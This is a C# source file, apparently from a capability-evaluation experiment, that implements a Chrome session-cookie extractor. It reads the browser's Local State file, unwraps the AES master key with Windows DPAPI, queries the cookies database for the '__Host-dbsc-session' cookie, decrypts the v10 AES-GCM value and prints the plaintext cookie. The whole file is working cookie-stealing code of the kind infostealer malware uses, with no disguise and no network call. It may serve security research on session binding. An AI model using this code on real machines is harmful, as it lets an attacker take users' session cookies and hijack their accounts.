using Microsoft.Data.Sqlite;
using System.Runtime.InteropServices;
using System.Text;
using System.Security.Cryptography;

namespace CapabilityEvaluator.Experiments;

internal static class DbscCookieExtractor
{
    public static string? ExtractCookie(string dbPath, string localStatePath)
    {
        // 1. Get the AES master key from Local State
        byte[]? masterKey = GetMasterKey(localStatePath);
        if (masterKey == null)
        {
            Console.WriteLine("[DEBUG] Failed to obtain AES master key from Local State.");
            return null;
        }

        using var connection = new SqliteConnection($"Data Source={dbPath};Mode=ReadOnly;Pooling=False");
        connection.Open();

        using var command = connection.CreateCommand();
        command.CommandText = "SELECT encrypted_value FROM cookies WHERE name = '__Host-dbsc-session'";

        using var reader = command.ExecuteReader();
        if (reader.Read() && !reader.IsDBNull(0))
        {
            byte[] encryptedBlob = reader.GetFieldValue<byte[]>(0);
            if (encryptedBlob.Length > 3 && encryptedBlob[0] == 'v' && encryptedBlob[1] == '1' && encryptedBlob[2] == '0')
            {
                return DecryptV10Cookie(encryptedBlob[3..], masterKey);
            }
        }
        return null;
    }

    private static byte[]? GetMasterKey(string localStatePath)
    {
        try
        {
            string json = File.ReadAllText(localStatePath);
            using var doc = System.Text.Json.JsonDocument.Parse(json);
            if (doc.RootElement.TryGetProperty("os_crypt", out var osCrypt) &&
                osCrypt.TryGetProperty("encrypted_key", out var keyEl))
            {
                string base64Key = keyEl.GetString()!;
                byte[] encryptedKey = Convert.FromBase64String(base64Key);

                // The first 5 bytes are the 'DPAPI' prefix
                byte[] dpapiBlob = encryptedKey[5..];

                IntPtr pDataIn = Marshal.AllocHGlobal(dpapiBlob.Length);
                Marshal.Copy(dpapiBlob, 0, pDataIn, dpapiBlob.Length);

                var dataIn = new DATA_BLOB { cbData = dpapiBlob.Length, pbData = pDataIn };
                DATA_BLOB dataOut;

                try
                {
                    if (CryptUnprotectData(ref dataIn, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, 0, out dataOut))
                    {
                        try
                        {
                            byte[] masterKey = new byte[dataOut.cbData];
                            Marshal.Copy(dataOut.pbData, masterKey, 0, dataOut.cbData);
                            Console.WriteLine($"[DEBUG] Successfully decrypted AES master key (Length: {masterKey.Length} bytes)");
                            return masterKey;
                        }
                        finally
                        {
                            LocalFree(dataOut.pbData);
                        }
                    }
                    else
                    {
                        Console.WriteLine($"[DEBUG] DPAPI failed on Local State key. Error: {Marshal.GetLastWin32Error()}");
                    }
                }
                finally
                {
                    Marshal.FreeHGlobal(pDataIn);
                }
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[DEBUG] Failed to read Local State: {ex.Message}");
        }
        return null;
    }

    private static string? DecryptV10Cookie(byte[] cipherText, byte[] masterKey)
    {
        try
        {
            // v10 layout: 12 bytes nonce, followed by ciphertext + 16 bytes tag
            if (cipherText.Length < 28) return null;

            var nonce = cipherText.AsSpan(0, 12);
            var tag = cipherText.AsSpan(cipherText.Length - 16, 16);
            var payload = cipherText.AsSpan(12, cipherText.Length - 12 - 16);

            var plaintext = new byte[payload.Length];

            using var aes = new AesGcm(masterKey, 16);
            aes.Decrypt(nonce, payload, tag, plaintext);

            string decryptedStr = Encoding.UTF8.GetString(plaintext);

            // Chrome v80+ prepends a 32-byte SHA-256 hash of the domain to the cookie
            if (plaintext.Length > 32)
            {
                string cookieVal = Encoding.UTF8.GetString(plaintext, 32, plaintext.Length - 32);
                Console.WriteLine($"[DEBUG] Successfully decrypted cookie (skipped 32-byte hash): '{cookieVal}'");
                return cookieVal;
            }
            else
            {
                Console.WriteLine($"[DEBUG] Successfully decrypted cookie (no hash prefix): '{decryptedStr}'");
                return decryptedStr;
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[DEBUG] AES-GCM decryption failed: {ex.Message}");
            return null;
        }
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct DATA_BLOB { public int cbData; public IntPtr pbData; }

    [DllImport("crypt32.dll", SetLastError = true, CharSet = CharSet.Auto)]
    private static extern bool CryptUnprotectData(
        ref DATA_BLOB pDataIn, IntPtr ppszDataDescr, IntPtr pOptionalEntropy,
        IntPtr pvReserved, IntPtr pPromptStruct, uint dwFlags, out DATA_BLOB pDataOut);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr LocalFree(IntPtr hMem);
}